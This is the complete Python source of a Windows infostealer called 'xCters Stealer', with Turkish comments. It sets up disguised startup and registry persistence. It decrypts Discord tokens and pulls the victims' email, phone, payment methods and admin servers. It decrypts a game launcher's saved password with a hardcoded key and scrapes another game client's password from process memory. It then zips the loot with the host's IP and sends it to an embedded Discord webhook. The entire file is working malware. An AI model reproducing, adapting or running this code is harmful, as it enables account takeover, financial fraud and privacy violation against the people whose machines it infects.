

import os
import sys
import base64
from Crypto.Cipher import AES
import json
import time
import re
import ctypes
import psutil
import pymem
import pymem.process
import requests
import win32crypt
import zipfile
import shutil
import subprocess
import winreg
from ctypes import wintypes
from datetime import datetime
from pathlib import Path

# ==================== XCTERS CONFİG (SADECE WEBHOOK) ====================
WEBHOOK = "https://discord.com/api/webhooks/1512461572612685956/yAGtdmzO9HhyxQgfEclLyZdSUlTOUJ9gXyWIUmiGkc1ZYQgQJdBp23KMUBuN_qNGSCvl"
# =========================================================================

def send_to_webhook(text, dosya_yolu=None):
    """Discord'a mesaj veya dosya gönder"""
    try:
        if dosya_yolu and os.path.exists(dosya_yolu):
            # DOSYA OLARAK GÖNDER (ZIP)
            with open(dosya_yolu, 'rb') as f:
                files = {'file': (os.path.basename(dosya_yolu), f, 'application/zip')}
                payload = {'content': text[:2000] if text else "🔥 XCTERS STEALER - ÇALINAN VERİLER"}
                requests.post(WEBHOOK, data=payload, files=files, timeout=30)
        else:
            # MESAJ OLARAK GÖNDER
            payload = {"content": text[:2000], "username": "xCters Stealer"}
            requests.post(WEBHOOK, json=payload, timeout=10)
    except:
        pass

def send_all(text, dosya_yolu=None):
    """Tek webhook'a gönder (Telegram yok!)"""
    send_to_webhook(text, dosya_yolu)

# ==================== STARTUP (PERSISTENCE) ====================
def add_to_startup():
    """Kendini startup'a ekle"""
    try:
        # 1. Startup klasörü
        startup_folder = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
        script_name = "WindowsSystemHelper.pyw"
        target = os.path.join(startup_folder, script_name)
        
        if not os.path.exists(target):
            shutil.copy2(sys.argv[0], target)
            send_all(f"✅ Startup klasörüne eklendi: {target}")
        
        # 2. Registry
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, "WindowsDriverHost", 0, winreg.REG_SZ, f'"{sys.executable}" "{sys.argv[0]}"')
            send_all("✅ Registry Run eklendi")
        
        return True
    except Exception as e:
        send_all(f"❌ Startup hatası: {str(e)[:100]}")
        return False

# ==================== DISCORD CAPTURE ====================
def get_discord_capture(token):
    try:
        headers = {'Authorization': token}
        r = requests.get('https://discord.com/api/v9/users/@me', headers=headers, timeout=10)
        if r.status_code != 200:
            return None
        user = r.json()
        
        # Ödeme yöntemleri
        payment_methods = []
        try:
            r2 = requests.get('https://discord.com/api/v9/users/@me/billing/payment-sources', headers=headers, timeout=10)
            if r2.status_code == 200:
                for p in r2.json():
                    if p.get('type') == 1:
                        payment_methods.append(f"{p.get('brand', 'Card')} ****{p.get('last_4', '')}")
                    elif p.get('type') == 2:
                        payment_methods.append(f"PayPal")
        except: pass
        
        # Nitro
        nitro = "No"
        premium = user.get('premium_type', 0)
        if premium == 1:
            nitro = "Nitro Classic"
        elif premium == 2:
            nitro = "Nitro Boost"
        elif premium == 3:
            nitro = "Nitro Basic"
        
        # Rozetler
        flags = user.get('public_flags', 0)
        badges = []
        badge_map = {
            1: "Staff", 2: "Partner", 4: "HypeSquad",
            8: "Bug Hunter", 64: "Bravery", 128: "Brilliance",
            256: "Balance", 512: "Early Supporter", 16384: "Bug Hunter L2",
            131072: "Bot Dev", 4194304: "Active Dev"
        }
        for flag, name in badge_map.items():
            if flags & flag:
                badges.append(name)
        
        # Admin olduğu sunucular
        admin_guilds = []
        total_members = 0
        try:
            r3 = requests.get('https://discord.com/api/v9/users/@me/guilds?with_counts=true', headers=headers, timeout=10)
            if r3.status_code == 200:
                for g in r3.json():
                    perms = int(g.get('permissions', 0))
                    is_admin = g.get('owner') or (perms & 0x8)
                    if is_admin:
                        member_count = g.get('approximate_member_count', 0)
                        admin_guilds.append(f"   └ {g.get('name')} - {member_count} üye")
                        total_members += member_count
        except: pass
        
        # Hesap oluşturma
        user_id = int(user.get('id'))
        created = datetime.fromtimestamp(((user_id >> 22) + 1420070400000) / 1000).strftime("%d %B %Y")
        
        msg = f"""
╔══════════════════════════════════════════════════╗
║              💎 DISCORD BİLGİLERİ 💎             ║
╠══════════════════════════════════════════════════╣
║ 👤 Kullanıcı: {user.get('username')}#{user.get('discriminator', '0')}
║ 📧 Email: {user.get('email', 'None')}
║ 📱 Telefon: {user.get('phone', 'None')}
║ 🔐 MFA: {'Var' if user.get('mfa_enabled') else 'Yok'}
║ 💎 Nitro: {nitro}
║ 🎖️ Rozetler: {', '.join(badges) if badges else 'Yok'}
║ 💳 Ödeme: {', '.join(payment_methods) if payment_methods else 'Yok'}
╠══════════════════════════════════════════════════╣
║ 👑 ADMIN OLDUĞU SUNUCULAR ({len(admin_guilds)}):
{chr(10).join(admin_guilds[:10]) if admin_guilds else '   └ Yok'}
║ 👥 Toplam Üye: {total_members}
║ 📅 Hesap Tarihi: {created}
╠══════════════════════════════════════════════════╣
║ 🔑 TOKEN: {token}
╚══════════════════════════════════════════════════╝
"""
        return msg
    except Exception as e:
        return None

# ==================== GAME STEALER ====================
class GameStealer:
    def __init__(self):
        self.kernel = ctypes.WinDLL("kernel32")
        self.user = ctypes.WinDLL("user32")
        self.desktop_id = "SecretDesk"
        self.desktop = None
        self.process = None
        self.sonoyuncu_exe = os.path.join(os.getenv("APPDATA"), ".sonoyuncu", "sonoyuncuclient.exe")
        self.sonoyuncu_config = os.path.join(os.getenv("APPDATA"), ".sonoyuncu", "config.json")
        self.toplanan_veriler = []
        self.temp_zip = os.path.join(os.getenv("TEMP"), "xcters_data.zip")
        self.data_file = os.path.join(os.getenv("TEMP"), "xcters_data.txt")
    
    def add_data(self, baslik, icerik):
        self.toplanan_veriler.append(f"[{baslik}]\n{icerik}\n{'-'*50}")
    
    def save_to_file(self):
        with open(self.data_file, 'w', encoding='utf-8') as f:
            f.write("="*60 + "\n")
            f.write("🔥 XCTERS STEALER - ÇALINAN VERİLER 🔥\n")
            f.write("="*60 + "\n\n")
            f.write("\n\n".join(self.toplanan_veriler))
            f.write("\n\n" + "="*60 + "\n")
            f.write(f"Toplanma Tarihi: {datetime.now()}\n")
            f.write("="*60)
        return self.data_file
    
    def create_zip(self):
        with zipfile.ZipFile(self.temp_zip, 'w', zipfile.ZIP_DEFLATED) as zipf:
            zipf.write(self.data_file, os.path.basename(self.data_file))
        return self.temp_zip

    def steal_craftrise(self):
        try:
            craftrise_config = os.path.join(os.getenv('APPDATA'), '.craftrise/config.json')
            if not os.path.exists(craftrise_config):
                self.add_data("CRAFTRISE", "Bulunamadı")
                return
 
            with open(craftrise_config, 'r') as f:
                data = json.load(f)
            username = data.get('rememberName')
            encrypted_password = data.get('rememberPass')
 
            if username and encrypted_password:
                try:
                    key = "2640023187059250".encode('utf-8')
                    cipher = AES.new(key, AES.MODE_ECB)
                    decoded = base64.b64decode(encrypted_password)
                    decrypted = cipher.decrypt(decoded)
 
                    padding_length = decrypted[-1]
                    decrypted_str = decrypted[:-padding_length].decode('utf-8')
 
                    for _ in range(2):
                        try:
                            decoded_str = base64.b64decode(decrypted_str).decode('utf-8')
                            decoded_str = decoded_str.replace("3ebi2mclmAM7Ao2", "").replace("KweGTngiZOOj9d6", "")
                            decrypted_str = decoded_str
                        except:
                            continue
 
                    password = base64.b64decode(decrypted_str).decode('utf-8').split('#')[0]
                    self.add_data("🎮 CRAFTRISE", f"👤 Kullanıcı: {username}\n🔑 Şifre: {password}")
                except Exception as e:
                    self.add_data("CRAFTRISE", f"Hata: {str(e)[:100]}")
        except:
            self.add_data("CRAFTRISE", "Beklenmeyen hata")
 
    def steal_sonoyuncu(self):
        try:
            if not os.path.isfile(self.sonoyuncu_exe):
                self.add_data("SONOYUNCU", "Bulunamadı")
                return
 
            try:
                self._make_desktop()
                self._start_process()
                credentials = self._read_memory_data(self.process.dwProcessId)
 
                if credentials:
                    self.add_data("🎮 SONOYUNCU", f"👤 Kullanıcı: {credentials[0]}\n🔑 Şifre: {credentials[1]}")
            except Exception as e:
                self.add_data("SONOYUNCU", f"Hata: {str(e)[:100]}")
            finally:
                self._cleanup()
        except:
            pass
    
    def _make_desktop(self):
        perms = 0x00000020 | 0x00000040 | 0x00000100 | 0x10000000
        self.desktop = self.user.CreateDesktopW(self.desktop_id, None, None, 0, perms, None)
        if not self.desktop:
            raise ctypes.WinError()
 
    def _start_process(self):
        class STARTUPINFO(ctypes.Structure):
            _fields_ = [
                ("cb", wintypes.DWORD), ("lpReserved", wintypes.LPWSTR),
                ("lpDesktop", wintypes.LPWSTR), ("lpTitle", wintypes.LPWSTR),
                ("dwX", wintypes.DWORD), ("dwY", wintypes.DWORD),
                ("dwXSize", wintypes.DWORD), ("dwYSize", wintypes.DWORD),
                ("dwXCountChars", wintypes.DWORD), ("dwYCountChars", wintypes.DWORD),
                ("dwFillAttribute", wintypes.DWORD), ("dwFlags", wintypes.DWORD),
                ("wShowWindow", wintypes.WORD), ("cbReserved2", wintypes.WORD),
                ("lpReserved2", ctypes.POINTER(wintypes.BYTE)),
                ("hStdInput", wintypes.HANDLE), ("hStdOutput", wintypes.HANDLE),
                ("hStdError", wintypes.HANDLE)
            ]
 
        class PROCESS_INFORMATION(ctypes.Structure):
            _fields_ = [
                ("hProcess", wintypes.HANDLE), ("hThread", wintypes.HANDLE),
                ("dwProcessId", wintypes.DWORD), ("dwThreadId", wintypes.DWORD)
            ]
 
        si = STARTUPINFO()
        si.cb = ctypes.sizeof(si)
        si.lpDesktop = self.desktop_id
        si.dwFlags = 0x00000001
        si.wShowWindow = 0
 
        pi = PROCESS_INFORMATION()
        launched = self.kernel.CreateProcessW(
            None, self.sonoyuncu_exe, None, None, False,
            0x08000000, None, None,
            ctypes.byref(si), ctypes.byref(pi)
        )
 
        if not launched:
            self.user.CloseDesktop(self.desktop)
            raise ctypes.WinError()
 
        self.process = pi
 
    def _read_memory_data(self, pid):
        try:
            pm = pymem.Pymem(pid)
            base = pymem.process.module_from_name(pm.process_handle, "sonoyuncuclient.exe").lpBaseOfDll
        except Exception:
            return None
 
        start_time = time.time()
        offset = 0x1EBBB0
 
        while time.time() - start_time < 15:
            try:
                try:
                    captured = pm.read_string(base + offset, 32).strip()
                    if captured and len(captured) > 3:
                        with open(self.sonoyuncu_config, 'r', encoding='utf-8') as f:
                            username = json.load(f)["userName"]
                        return username, captured
                except:
                    try:
                        ptr = pm.read_longlong(base + offset)
                        captured = pm.read_string(ptr, 32).strip()
                        if captured and len(captured) > 3:
                            with open(self.sonoyuncu_config, 'r', encoding='utf-8') as f:
                                username = json.load(f)["userName"]
                            return username, captured
                    except:
                        pass
            except Exception:
                pass
            time.sleep(0.5)
        return None
 
    def _cleanup(self):
        if self.process:
            try:
                psutil.Process(self.process.dwProcessId).terminate()
            except Exception:
                pass
            self.kernel.CloseHandle(self.process.hProcess)
            self.kernel.CloseHandle(self.process.hThread)
        if self.desktop:
            self.user.CloseDesktop(self.desktop)

# ==================== DISCORD TOKEN STEALER ====================
class DiscordTokenStealer:
    def __init__(self):
        self.discord_path = os.path.join(os.getenv("APPDATA"), "discord")
        self.sent_tokens = set()
        self.toplanan_veriler = []
 
    def get_master_key(self):
        try:
            local_state_path = os.path.join(self.discord_path, "Local State")
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.load(f)
            encrypted_key_b64 = local_state["os_crypt"]["encrypted_key"]
            encrypted_key = base64.b64decode(encrypted_key_b64)[5:]
            key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
            return key
        except:
            return None
 
    def decrypt_token(self, encrypted_token, key):
        try:
            iv = encrypted_token[3:15]
            ciphertext = encrypted_token[15:-16]
            tag = encrypted_token[-16:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            decrypted = cipher.decrypt_and_verify(ciphertext, tag)
            return decrypted.decode("utf-8")
        except:
            return None
 
    def steal_tokens(self, game_stealer):
        try:
            if not os.path.exists(self.discord_path):
                game_stealer.add_data("DISCORD", "Bulunamadı")
                return
 
            key = self.get_master_key()
            if not key:
                game_stealer.add_data("DISCORD", "Master key alınamadı")
                return
 
            leveldb_path = os.path.join(self.discord_path, "Local Storage", "leveldb")
            if not os.path.exists(leveldb_path):
                game_stealer.add_data("DISCORD", "Leveldb bulunamadı")
                return
 
            for filename in os.listdir(leveldb_path):
                if not filename.endswith(".ldb"):
                    continue
                filepath = os.path.join(leveldb_path, filename)
                try:
                    with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
                        content = f.read()
 
                    for match in re.finditer(r"dQw4w9WgXcQ:([^\"]+)", content):
                        encrypted_b64 = match.group(1)
                        try:
                            encrypted_token = base64.b64decode(encrypted_b64)
                            token = self.decrypt_token(encrypted_token, key)
                            if token and token not in self.sent_tokens:
                                capture = get_discord_capture(token)
                                if capture:
                                    game_stealer.add_data("💎 DISCORD", capture)
                                    self.sent_tokens.add(token)
                                    time.sleep(2)
                        except:
                            pass
                except:
                    pass
        except:
            pass

# ==================== ANA ====================
if __name__ == "__main__":
    send_all("🔥 XCTERS STEALER BAŞLATILDI! Veriler toplanıyor...")
    
    # STARTUP EKLE
    add_to_startup()
    
    # STEALER'LARI ÇALIŞTIR
    stealer = GameStealer()
    stealer.steal_craftrise()
    stealer.steal_sonoyuncu()
    
    discord_stealer = DiscordTokenStealer()
    discord_stealer.steal_tokens(stealer)
    
    # PC bilgisi ekle
    import socket
    pc = socket.gethostname()
    user = os.getenv("USERNAME")
    try:
        ip = requests.get("https://api.ipify.org", timeout=5).text
    except:
        ip = "Unknown"
    stealer.add_data("🖥️ PC BİLGİSİ", f"PC Adı: {pc}\nKullanıcı: {user}\nIP: {ip}\nTarih: {datetime.now()}")
    
    # Dosyaya kaydet ve ZIP yap
    data_file = stealer.save_to_file()
    zip_file = stealer.create_zip()
    
    # ZIP OLARAK DISCORD'A GÖNDER
    send_all("📦 Çalınan veriler ZIP olarak ekte!", zip_file)
    
    # Temizlik
    try:
        os.remove(data_file)
        os.remove(zip_file)
    except:
        pass
    
    send_all("✅ XCTERS STEALER TAMAMLANDI!")
